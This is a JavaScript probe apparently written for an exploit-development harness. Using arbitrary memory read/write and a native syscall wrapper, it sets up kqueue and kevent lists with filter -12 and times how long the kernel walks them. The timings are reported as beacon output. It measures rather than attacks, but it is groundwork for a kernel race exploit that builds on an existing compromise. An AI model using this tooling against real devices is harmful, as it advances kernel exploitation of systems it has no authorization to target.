// probe530 — EVFILT -12 global walk hold: bundled measurement (safe).
//
// Harness write8/write64 are confined to the stage arena, so the watch page P
// is written with syscalls: a 0xff buffer is pushed through a socketpair into
// P, and read(/dev/zero) zeroes it later.  The whole timed sequence is in ONE
// round, so there is no JS round transition between head and tail sentinels.
//
// List: head sentinel node 0 on kqS, N bulk nodes on kqP, tail sentinel last on
// kqT.  All use filter -12, fflags=EQ(1), data=0.  P is 0xff (false) during
// the arm, then zeroed; the next HPET poll hits.
//   t0 -> kevent(kqS) returns as the walk starts (head is node 0)
//   t1 -> kevent(kqT) should return only when the walk reaches the last node
//   t2 -> dWalkUs = t2-t1 is the remaining hold after the head return.
const SYS = {
  mmap: 477, open: 5, read: 3, write: 4, socketpair: 135, kqueue: 362, kevent: 363, clock_gettime: 232,
};
const P530_N = 0x400;            // 1024 idents; one page, test-sized
const P530_LOW = [0x10000000, 0x20000000, 0x30000000];
const P530_MAP_PRIV_ANON = 0x1002;
const P530_MAP_FIXED_EXCL = 0x5012;
const P530_FILTER12 = 0x0001fff4;
const CLOCK_MONOTONIC = 4;
let p530_ch = 0, p530_ev = 0, p530_ts = 0, p530_t0 = 0, p530_t1 = 0, p530_t2 = 0;
let p530_ff = 0, p530_zp = 0, p530_sv = 0;
let p530_P = -1, p530_zeroFd = -1, p530_svR = -1, p530_svW = -1;
let p530_kqS = -1, p530_kqT = -1, p530_kqP = -1;
let p530_fillW = -2, p530_fillR = -2, p530_armHead = -2, p530_armBulk = -2, p530_armTail = -2;
let p530_zeroRet = -2, p530_headRet = -2, p530_tailRet = -2;
let p530_d1 = -1, p530_d2 = -1, p530_us0 = 0, p530_us1 = 0, p530_us2 = 0;
function fillM12(base, count, ident0, step) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i * step) & 0x7fffffffn);
    write32(b + 8, P530_FILTER12);
    write32(b + 0xc, 1);
    write64(b + 0x10, 0n);
    write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  p530_ch = malloc((P530_N + 2) * 0x20);
  p530_ev = malloc(0x40);
  p530_ts = malloc(16); write64(p530_ts, 2n); write64(p530_ts + 8, 0n);
  p530_t0 = malloc(16); p530_t1 = malloc(16); p530_t2 = malloc(16);
  p530_ff = malloc(P530_N); for (let i = 0; i < P530_N; i++) write8(p530_ff + i, 0xff);
  p530_sv = malloc(8);
  const s = '/dev/zero';
  p530_zp = malloc(s.length + 1);
  for (let i = 0; i < s.length; i++) write8(p530_zp + i, s.charCodeAt(i));
  write8(p530_zp + s.length, 0);
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) {
    const calls = [];
    for (let i = 0; i < P530_LOW.length; i++)
      calls.push(call(SYS.mmap, [P530_LOW[i], 0x4000, 3, P530_MAP_FIXED_EXCL, -1, 0], 'mapP' + i));
    calls.push(call(SYS.open, [p530_zp, 0, 0], 'zero'));
    calls.push(call(SYS.socketpair, [1, 1, 0, p530_sv], 'sp'));
    calls.push(call(SYS.kqueue, [], 'kqS'));
    calls.push(call(SYS.kqueue, [], 'kqT'));
    calls.push(call(SYS.kqueue, [], 'kqP'));
    calls.push(ER);
    return calls;
  }
  if (R === 1) {
    if (p530_P < 0) return [ER];
    fillM12(p530_ch, 1, p530_P, 1);
    fillM12(p530_ch + 0x20, P530_N, p530_P, 1);
    fillM12(p530_ch + 0x20 + P530_N * 0x20, 1, p530_P, 1);
    return [
      call(SYS.write, [p530_svW, p530_ff, P530_N], 'fillW'),
      call(SYS.read, [p530_svR, p530_P, P530_N], 'fillR'),
      call(SYS.kevent, [p530_kqS, p530_ch, 1, 0, 0, 0], 'armHead'),
      call(SYS.kevent, [p530_kqP, p530_ch + 0x20, P530_N, 0, 0, 0], 'armBulk'),
      call(SYS.kevent, [p530_kqT, p530_ch + 0x20 + P530_N * 0x20, 1, 0, 0, 0], 'armTail'),
      call(SYS.read, [p530_zeroFd, p530_P, P530_N], 'zeroPage'),
      call(SYS.clock_gettime, [CLOCK_MONOTONIC, p530_t0], 't0'),
      call(SYS.kevent, [p530_kqS, 0, 0, p530_ev, 1, p530_ts], 'headBlock'),
      call(SYS.clock_gettime, [CLOCK_MONOTONIC, p530_t1], 't1'),
      call(SYS.kevent, [p530_kqT, 0, 0, p530_ev, 1, p530_ts], 'tailBlock'),
      call(SYS.clock_gettime, [CLOCK_MONOTONIC, p530_t2], 't2'),
      ER,
    ];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const u64 = (a) => { try { return read_qword(read_memory(a, 8, 'r'), 0); } catch (e) { return -1n; } };
  const usec = (a) => {
    const s = u64(a), n = u64(a + 8);
    if (s < 0n || n < 0n) return -1;
    return Number(s) * 1000000 + Number(n) / 1000;
  };
  if (R === 0) {
    p530_P = -1;
    for (let i = 0; i < P530_LOW.length; i++) if (num(v[1 + i]) === P530_LOW[i]) { p530_P = P530_LOW[i]; break; }
    p530_zeroFd = num(v[4]);
    p530_svR = -1; p530_svW = -1;
    try { p530_svR = read_uint32(read_memory(p530_sv, 4, 's'), 0); p530_svW = read_uint32(read_memory(p530_sv + 4, 4, 's'), 0); } catch (e) {}
    p530_kqS = num(v[5]); p530_kqT = num(v[6]); p530_kqP = num(v[7]);
    beacon('P530R', `P=${p530_P}|zero=${p530_zeroFd}|sp=${p530_svR},${p530_svW}|kq=${p530_kqS},${p530_kqT},${p530_kqP}`);
    return false;
  }
  if (R === 1) {
    p530_fillW = num(v[1]); p530_fillR = num(v[2]);
    p530_armHead = num(v[3]); p530_armBulk = num(v[4]); p530_armTail = num(v[5]);
    p530_zeroRet = num(v[6]); p530_headRet = num(v[8]); p530_tailRet = num(v[10]);
    p530_us0 = usec(p530_t0); p530_us1 = usec(p530_t1); p530_us2 = usec(p530_t2);
    if (p530_us0 >= 0 && p530_us1 >= 0 && p530_us2 >= 0) { p530_d1 = p530_us1 - p530_us0; p530_d2 = p530_us2 - p530_us1; }
    beacon('P530A', `fill=${p530_fillW}/${p530_fillR}|head=${p530_armHead}|bulk=${p530_armBulk}|tail=${p530_armTail}|zero=${p530_zeroRet}|blk=${p530_headRet}|tblk=${p530_tailRet}`);
    beacon('P530T', `dHeadUs=${p530_d1}|dWalkUs=${p530_d2}|t=${p530_us0},${p530_us1},${p530_us2}`);
    return false;
  }
  beacon('P530', `P=${p530_P}|dHeadUs=${p530_d1}|dWalkUs=${p530_d2}`);
  return false;
}
function poc_finish() {}
